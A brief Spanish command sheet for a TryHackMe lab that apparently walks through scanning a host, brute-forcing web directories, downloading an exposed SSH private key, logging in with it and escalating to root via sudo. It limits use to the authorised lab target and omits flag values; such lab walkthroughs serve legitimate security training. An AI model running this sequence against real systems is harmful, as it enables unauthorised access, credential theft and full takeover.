# Secuencia de comandos — LAB-019

Ejecutar únicamente contra el objetivo autorizado del laboratorio TryHackMe.

## Reconocimiento

```bash
nmap -sC -sV -oN nmap-inicial.txt 10.65.129.9
```

## Revisión web

```bash
curl -i http://10.65.129.9/
gobuster dir -u http://10.65.129.9/ -w <RUTA_A_WORDLIST>
curl -i http://10.65.129.9/sitemap/.ssh/
wget http://10.65.129.9/sitemap/.ssh/id_rsa
```

Sustituye `<RUTA_A_WORDLIST>` por una lista instalada en tu sistema. No guardes la clave descargada en este repositorio.

## Acceso SSH

```bash
chmod 600 id_rsa
ssh -i id_rsa jessie@10.65.129.9
```

## Escalada y comprobación

```bash
sudo -l
sudo /bin/bash
whoami
```

La comprobación final esperada para la escalada es `root`. Se omiten los valores de las banderas.
